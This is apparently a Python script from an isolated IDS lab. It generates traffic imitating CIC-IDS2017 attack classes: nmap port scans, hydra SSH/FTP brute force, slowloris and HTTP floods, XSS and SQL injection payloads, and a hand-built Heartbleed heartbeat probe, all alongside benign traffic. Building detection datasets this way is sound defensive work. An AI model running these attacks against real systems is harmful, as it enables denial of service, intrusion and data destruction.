"""
Attack / traffic scenarios for the isolated IDS lab. Runs INSIDE the attacker container.
Every scenario name equals the CIC-IDS2017 label it imitates, so ground truth lines up with the model.

    python3 /opt/scenarios.py <scenario> --target victim --duration 60
"""
import argparse, random, socket, ssl, string, struct, subprocess, threading, time
import requests

WORDLIST = "/opt/wordlist.txt"


def run(cmd, duration):
    print("$", " ".join(cmd), flush=True)
    try:
        subprocess.run(cmd, timeout=duration, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except subprocess.TimeoutExpired:
        pass


def portscan(t, d):            # SYN scan of the first 10k ports, repeated until time is up
    end = time.time() + d
    while time.time() < end:
        run(["nmap", "-sS", "-p", "1-10000", "-T4", "-n", t], max(1, end - time.time()))


def _patator(proto, t, d):
    """Loop hydra with many parallel tasks for the full duration (one run rarely fills it:
    the wordlist is only ~400 words), so the flow volume/rate resembles a real brute force."""
    end = time.time() + d
    while time.time() < end:
        run(["hydra", "-l", "labuser", "-P", WORDLIST, "-t", "16", "-I", f"{proto}://{t}"],
            max(1, end - time.time()))


def ssh_patator(t, d):
    _patator("ssh", t, d)


def ftp_patator(t, d):
    _patator("ftp", t, d)


def dos_slowloris(t, d):
    run(["slowhttptest", "-c", "800", "-H", "-i", "10", "-r", "100", "-t", "GET",
         "-u", f"http://{t}/", "-l", str(d), "-p", "3"], d + 10)


def _http_flood(t, d, threads=40):
    """Unique-URL GET flood (Hulk-style cache-busting). DDoS = same thing from several attacker containers."""
    end = time.time() + d
    def worker():
        s = requests.Session()
        while time.time() < end:
            q = "".join(random.choices(string.ascii_lowercase, k=8))
            try:
                s.get(f"http://{t}/?{q}={q}", timeout=3, headers={"Cache-Control": "no-cache"})
            except requests.RequestException:
                s = requests.Session()
    ts = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    [x.start() for x in ts]; [x.join() for x in ts]


def dos_hulk(t, d):
    _http_flood(t, d)


def ddos(t, d):
    _http_flood(t, d)


WEB_PAYLOADS = {
    "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg/onload=alert(1)>"],
    "sqli": ["1 OR 1=1", "1 UNION SELECT pw FROM users", "1; DROP TABLE items--", "1 AND 1=2 UNION SELECT name FROM users"],
}


def web_attack(t, d):
    end = time.time() + d
    s = requests.Session()
    while time.time() < end:
        for p in WEB_PAYLOADS["xss"]:
            s.get(f"http://{t}/search", params={"q": p}, timeout=5)
        for p in WEB_PAYLOADS["sqli"]:
            s.get(f"http://{t}/item", params={"id": p}, timeout=5)
        for pw in random.sample(open(WORDLIST).read().split(), 20):     # login brute force
            s.post(f"http://{t}/login", data={"user": "admin", "pw": pw}, timeout=5)
        time.sleep(0.2)


def bot(t, d):
    """C2-beacon-style traffic (CIC-IDS2017's Bot class = the Ares botnet): small, low-volume
    check-ins at a FIXED mechanical interval, unlike BENIGN's randomised human-like pauses -
    that regularity is the main behavioural signature distinguishing a bot from a real user."""
    end = time.time() + d
    s = requests.Session()
    while time.time() < end:
        try:
            s.get(f"http://{t}/", headers={"X-Beacon-Id": "ares-001"}, timeout=5)
        except requests.RequestException:
            s = requests.Session()
        time.sleep(5)


def infiltration(t, d):
    """Simulates CIC-IDS2017's Infiltration pattern: a foothold doing quiet internal
    reconnaissance (sparse connect-probes to several ports, well spaced out) interleaved with
    occasional larger downloads (exfiltration) - low volume and irregular timing, unlike
    PortScan's fast sweep, DoS's flood, or Bot's fixed-interval beacon."""
    end = time.time() + d
    s = requests.Session()
    probe_ports = [21, 22, 80, 443, 3306, 5432, 8080]
    while time.time() < end:
        for p in random.sample(probe_ports, min(3, len(probe_ports))):
            try:
                c = socket.create_connection((t, p), timeout=2)
                c.close()
            except OSError:
                pass
            time.sleep(random.uniform(2, 5))
        try:
            s.get(f"http://{t}/", timeout=5)
        except requests.RequestException:
            s = requests.Session()
        time.sleep(random.uniform(5, 10))


def _tls_client_hello():
    """Hand-built TLS1.0 ClientHello whose extensions advertise heartbeat support
    (RFC 6520 extension type 0x000f) - the thing CVE-2014-0160 needs a client to offer."""
    random_bytes = bytes(random.randint(0, 255) for _ in range(32))
    cipher_suites = [0x002f, 0x0035, 0x000a, 0x0033, 0x0039, 0x0004, 0x0005]
    ciphers = b"".join(struct.pack(">H", c) for c in cipher_suites)
    heartbeat_ext = struct.pack(">HHB", 0x000f, 1, 1)   # type, ext-length, mode=peer_allowed_to_send
    extensions = heartbeat_ext
    body = (struct.pack(">H", 0x0301) + random_bytes
            + b"\x00"                                    # session id length
            + struct.pack(">H", len(ciphers)) + ciphers
            + b"\x01\x00"                                 # compression methods: 1 method, null
            + struct.pack(">H", len(extensions)) + extensions)
    handshake = b"\x01" + struct.pack(">I", len(body))[1:] + body   # msg_type=ClientHello, 3-byte length
    record = b"\x16" + struct.pack(">H", 0x0301) + struct.pack(">H", len(handshake)) + handshake
    return record


def _tls_heartbeat_request(claimed_len=0x4000, actual_payload=b"bleed"):
    """A Heartbeat Request (RFC 6520 message type 1) whose claimed payload_length is far
    larger than the bytes actually sent - the mismatch a patched OpenSSL now rejects, but
    which is exactly the wire shape (tiny request, oversized claim) CIC-IDS2017's Heartbleed
    flows have: this is what we want the IDS to recognise, independent of whether the
    specific OpenSSL build is still vulnerable to the 2014 memory-disclosure bug itself."""
    hb_body = struct.pack(">B H", 1, claimed_len) + actual_payload + (b"\x00" * 16)
    record = b"\x18" + struct.pack(">H", 0x0301) + struct.pack(">H", len(hb_body)) + hb_body
    return record


def heartbleed(t, d):
    """Simulates CIC-IDS2017's Heartbleed class (CVE-2014-0160): a TLS ClientHello that
    advertises heartbeat support, followed by a Heartbeat Request whose claimed payload size
    is far bigger than what was actually sent - against this lab's stunnel TLS front-end on
    :443. Modern OpenSSL/stunnel are patched, so no memory is actually leaked; the goal here
    is the same anomalous flow shape (tiny asymmetric TLS exchange, abnormal record sizing)
    the dataset's Heartbleed flows have, for the IDS to classify."""
    end = time.time() + d
    while time.time() < end:
        try:
            s = socket.create_connection((t, 443), timeout=5)
            s.sendall(_tls_client_hello())
            try:
                s.recv(4096)
            except socket.timeout:
                pass
            s.sendall(_tls_heartbeat_request())
            try:
                s.recv(4096)
            except socket.timeout:
                pass
            s.close()
        except OSError:
            pass
        time.sleep(1)


def benign(t, d):
    """Normal-looking user: browsing, searching, the odd login, an SSH banner grab, a short FTP login."""
    end = time.time() + d
    s = requests.Session()
    while time.time() < end:
        try:
            s.get(f"http://{t}/", timeout=5)
            s.get(f"http://{t}/item", params={"id": random.randint(1, 3)}, timeout=5)
            s.get(f"http://{t}/search", params={"q": random.choice(["router", "switch", "firewall"])}, timeout=5)
            if random.random() < 0.2:
                s.post(f"http://{t}/login", data={"user": "admin", "pw": "s3cret"}, timeout=5)
            if random.random() < 0.1:
                c = socket.create_connection((t, 22), timeout=3); c.recv(64); c.close()
        except (requests.RequestException, OSError):
            pass
        time.sleep(random.uniform(0.5, 3))


SCENARIOS = {"PortScan": portscan, "SSH-Patator": ssh_patator, "FTP-Patator": ftp_patator,
             "DoS slowloris": dos_slowloris, "DoS Hulk": dos_hulk, "DDoS": ddos,
             "Web Attack": web_attack, "Bot": bot, "Infiltration": infiltration,
             "Heartbleed": heartbleed, "BENIGN": benign}

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("scenario", choices=SCENARIOS)
    ap.add_argument("--target", default="victim")
    ap.add_argument("--duration", type=int, default=60)
    a = ap.parse_args()
    SCENARIOS[a.scenario](a.target, a.duration)
